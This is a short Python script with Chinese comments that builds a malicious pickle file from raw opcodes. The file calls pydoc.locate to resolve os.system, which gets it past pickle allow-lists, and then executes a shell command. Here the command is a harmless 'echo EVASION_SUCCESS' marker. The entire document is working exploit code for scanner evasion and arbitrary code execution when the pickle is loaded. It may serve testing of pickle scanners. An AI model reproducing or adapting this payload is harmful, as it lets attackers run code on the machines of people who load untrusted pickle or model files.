import struct

def generate_opcodes():
    # 策略 F: 利用 pydoc.locate 动态解析
    # pydoc 是文档工具，通常白名单。
    # locate 函数可以根据字符串返回对象。
    
    ops = []
    ops.append(b'\x80\x03') # PROTOCOL 3
    
    # --- Step 1: 加载 pydoc.locate ---
    ops.append(b'cpydoc\nlocate\n')
    
    # --- Step 2: 解析 "os.system" ---
    # 参数: "os.system"
    ops.append(b'X\x09\x00\x00\x00os.system')
    ops.append(b'\x85') # TUPLE1
    ops.append(b'R')    # REDUCE -> 返回 os.system 函数
    
    # --- Step 3: 执行命令 ---
    # 此时栈顶: [os.system]
    ops.append(b'X\x14\x00\x00\x00echo EVASION_SUCCESS')
    ops.append(b'\x85')
    ops.append(b'R')
    ops.append(b'.')
    
    return b''.join(ops)

def generate():
    payload = generate_opcodes()
    save_path = "evasion_sample.pkl"
    with open(save_path, "wb") as f:
        f.write(payload)
    print(f"生成完毕: {save_path} (利用 pydoc.locate 逃逸)")

if __name__ == "__main__":
    generate()
